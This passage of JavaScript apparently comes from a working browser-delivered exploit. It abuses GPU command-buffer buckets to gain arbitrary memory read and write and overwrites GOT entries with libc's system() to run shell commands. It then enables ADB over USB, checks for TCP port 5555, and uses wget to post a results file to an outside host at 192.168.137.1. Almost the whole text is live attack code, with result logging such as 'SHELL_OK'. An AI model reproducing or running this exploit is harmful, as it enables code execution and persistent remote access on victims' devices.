        var pRCPD = runShellCmd("grep -q 'p[0-9][0-9]' " + D + "/rc_out.txt 2>/dev/null", tag + "PPD");
        runShellCmd("wget -q --post-file=" + D + "/rc_out.txt http://192.168.137.1:80/rb 2>/dev/null", tag + "W2");
        var pSvc = runShellCmd("test \"$(getprop init.svc.adbd)\" = running", tag + "PS");
        var pPort = runShellCmd("getprop service.adb.tcp.port | grep -q 5555", tag + "PP");
        sync("root.markers", "s2=" + mS2.exit + " ok=" + mOK.exit +
             " fk=" + mFK.exit + " nf=" + mNF.exit + " e=" + mE.exit +
             " c2=" + mC2.exit + " c3=" + mC3.exit +
             " uid0=" + mUID.exit + " uidany=" + mUID2.exit +
             " sid=" + mSID.exit + " ab=" + mAB.exit + " dn=" + mDN.exit +
             " ch=" + mCH.exit + " xe=" + mXE.exit + " jsuid=" + mJSUID.exit +
             " enoent=" + mXENOENT.exit + " enoexec=" + mXENOEXEC.exit +
             " eacces=" + mXEEACCES.exit + " eperm=" + mXEEPERM.exit +
             " efault=" + mXEFAULT.exit + " einval=" + mXEINVAL.exit +
             " enomem=" + mXENOMEM.exit + " eagain=" + mXAGAIN.exit);
        sync("root.poll", "rc=" + pRC.exit + " rcr=" + pRCR.exit + " rcf=" + pRCF.exit +
             " rc0=" + pRC0.exit + " rck=" + pRCK.exit + " rcp=" + pRCPD.exit +
             " svc=" + pSvc.exit + " port=" + pPort.exit);
        /* USB ADB setup — from uid 10059 (runShellCmd is NOT root) */
        var hub = runShellCmd(
          "echo 1 > /sys/devices/platform/soc/soc:qcom,usb-hub-data/hubPowerCtrl",
          tag + "HUB");
        var usbCfg = runShellCmd(
          "setprop persist.sys.usb.config mtp,adb",
          tag + "UCFG");
        runShellCmd("sleep 3", tag + "AW");
        var pidChk = runShellCmd("pidof adbd >/dev/null 2>&1", tag + "PID");
        var svcChk = runShellCmd("getprop init.svc.adbd | grep -q running", tag + "SVC");
        var cfgChk = runShellCmd("getprop persist.sys.usb.config | grep -q adb", tag + "CFG");
        sync("root.usbadb", "hub=" + hub.exit +
             " ucfg=" + usbCfg.exit +
             " pid=" + pidChk.exit +
             " svc=" + svcChk.exit + " cfg=" + cfgChk.exit);
        return { err: null, shellOk: true, via: "root_adb", fw: fw,
                 libBase: cand.libBase, dAbs: dAbs, helperId: helperId,
                 libcBase: libcBase, systemAddr: systemAddr,
                 elapsed: 0, restored: true, pPabs: pPabs,
                 foundFbi: foundFbi, corruptId: cand.cid,
                 helperOff: cand.helperOff, A: A, B: B };
      }

      /* Safe arbitrary write test to the leaked helper bucket16 data slot. */
      var scratch = cand.helperPtr;
      var testVal = 0x1122334455667788n;
      var wtCtx = injectBlock(tag + "WT", 12, (function (scratch, testVal) {
        return function (c) {
          var b = new RawCmdBuf();
          b.setBucketDataImmediate(cand.cid, cand.helperOff + 8, u64bytes(scratch));
          b.setBucketDataImmediate(helperId, 0, u64bytes(testVal));
          return b;
        };
      })(scratch, testVal), true);
      if (!wtCtx) return { err: "WT_FAIL" };
      var back = absRead(scratch, 8);
      var backVal = back ? bufU64(back, 0) : 0n;
      sync(tag + ".wtest", "scratch=0x" + scratch.toString(16) +
           " val=0x" + backVal.toString(16) + " ok=" + (backVal === testVal));
      if (backVal !== testVal) return { err: "WT_MISMATCH" };

      /* Prepare command bucket (GetAsStrings layout) and output bucket. */
      var cmd = "exit 0";
      var cmdData = [1, 0, 0, 0, cmd.length, 0, 0, 0];
      for (var ci2 = 0; ci2 < cmd.length; ci2++) cmdData.push(cmd.charCodeAt(ci2));
      cmdData.push(0);
      var CMD_BUCKET = 20000, OUT_BUCKET = 20001;
      var prepCtx = injectBlock(tag + "CMD", 14, function (c) {
        var b = new RawCmdBuf();
        b.setBucketSize(CMD_BUCKET, cmdData.length);
        b.setBucketDataImmediate(CMD_BUCKET, 0, cmdData);
        b.setBucketSize(OUT_BUCKET, 0);
        return b;
      });
      if (!prepCtx) return { err: "CMD_PREP_FAIL" };

      /* Save the original GOT values so we can restore them immediately. */
      var oldGot = [];
      for (var gi2 = 0; gi2 < gotSlots.length; gi2++) {
        oldGot.push(ru64(gotSlots[gi2].got));
      }

      /* One raw block: overwrite GOT slot(s) with system, then immediately
         ShaderSourceBucket + GetShaderSource -> SetFromString -> strlen(cmd)
         -> system("exit 0").  system returns 0 so SetFromString's size is 1
         (safe 1-byte copy), whereas real strlen("exit 0") would give size 7. */
      var trigEntries = gotSlots.length * 12 + 6;
      var t0 = Date.now();
      var trCtx = injectBlock(tag + "TRIG", trigEntries,
        (function (gotSlots, systemAddr) {
          return function (c) {
            var b = new RawCmdBuf();
            for (var i = 0; i < gotSlots.length; i++) {
              b.setBucketDataImmediate(cand.cid, cand.helperOff + 8,
                                       u64bytes(gotSlots[i].got));
              b.setBucketDataImmediate(helperId, 0, u64bytes(systemAddr));
            }
            b.shaderSourceBucket(SHADER_ID, CMD_BUCKET);
            b.getShaderSource(SHADER_ID, OUT_BUCKET);
            return b;
          };
        })(gotSlots, systemAddr));
      var elapsed = Date.now() - t0;

      /* Restore the original GOT values right away. */
      var restored = true;
      for (var gj = 0; gj < gotSlots.length; gj++) {
        var restoreCtx = injectBlock(tag + "REST" + gj, 12,
          (function (got, oldv) {
            return function (c) {
              var b = new RawCmdBuf();
              b.setBucketDataImmediate(cand.cid, cand.helperOff + 8, u64bytes(got));
              b.setBucketDataImmediate(helperId, 0, u64bytes(oldv));
              return b;
            };
          })(gotSlots[gj].got, oldGot[gj]), true);
        if (!restoreCtx) restored = false;
      }
      var restOk = true;
      for (var gj2 = 0; gj2 < gotSlots.length; gj2++) {
        var rback = absRead(gotSlots[gj2].got, 8);
        if (!rback || bufU64(rback, 0) !== oldGot[gj2]) restOk = false;
      }

      /* Read OUT_BUCKET size: real strlen("exit 0") would make it 7;
         system("exit 0") returning 0 makes SetFromString set size 1. */
      var outSizeBase = (ringSize - 0x4800) >>> 0;
      rawWriteBytes((ringBase + outSizeBase) >>> 0, [0, 0, 0, 0]);
      var osCtx = injectBlock(tag + "OUTS", 7, function (c) {
        var b = new RawCmdBuf();
        b.getBucketStart(OUT_BUCKET, ringId, outSizeBase, 0, 0, 0);
        return b;
      }, true);
      var osb = rawReadBytes((ringBase + outSizeBase) >>> 0, 4);
      var outSize = (osb ? rd32(osb, 0) : 0) >>> 0;
      sync(tag + ".exec", "elapsed=" + elapsed + " ok=" + !!trCtx +
           " ge=" + (trCtx ? trCtx.glError : "?") + " outSize=0x" +
           outSize.toString(16) + " restored=" + (restored && restOk));
      if (!trCtx) return { err: "TRIG_FAIL" };
      if (outSize !== 1) {
        return { err: "NO_SHELL_EFFECT", details: "outSize=0x" + outSize.toString(16) };
      }
      return { err: null, shellOk: true, bad: badIdx.length, corruptId: cand.cid,
               libBase: cand.libBase, dAbs: dAbs, helperId: helperId,
               libcBase: libcBase, systemAddr: systemAddr, outSize: outSize,
               elapsed: elapsed, restored: restored && restOk,
               A: A, B: B, helperOff: cand.helperOff };
    }

    sync("caps", "maxDraw=" + gl.getParameter(gl.MAX_DRAW_BUFFERS) +
         " maxColor=" + gl.getParameter(gl.MAX_COLOR_ATTACHMENTS));
    var res = attemptExploit("x", 20, 4000, 3000, 8000, 10000, 11000,
                             16000, 16500, 17000, 0x7100, 0x7301);
    if (res.err) {
      sync("verdict", "FAIL " + res.err + " " + (res.details || ""));
    } else if (res.shellOk) {
      sync("verdict", "SHELL_OK via=" + (res.via || "got") +
           " libbase=0x" + res.libBase.toString(16) +
           " libc=0x" + res.libcBase.toString(16) +
           " system=0x" + res.systemAddr.toString(16) +
           " D=0x" + res.dAbs.toString(16) +
           " helper=" + res.helperId +
           (res.outSize !== undefined ? " outSize=0x" + res.outSize.toString(16) : "") +
           " elapsed=" + res.elapsed +
           " restored=" + res.restored + " corrupt=" + res.corruptId +
           (res.pPabs !== undefined ? " P=0x" + res.pPabs.toString(16) : ""));
    } else {
      sync("verdict", "ARB_READ_OK libbase=0x" + res.libBase.toString(16) +
           " D=0x" + res.dAbs.toString(16) +
           " helper=" + res.helperId + " corrupt=" + res.corruptId);
    }
    if (res && res.fw) {
      try {
        var fwEl = document.getElementById("fw");
        if (fwEl) fwEl.textContent = "FW " + res.fw;
      } catch (e) {}
    }
    return res;
  }

  window.PSP_ROOT_ADB = { run: run };
})();
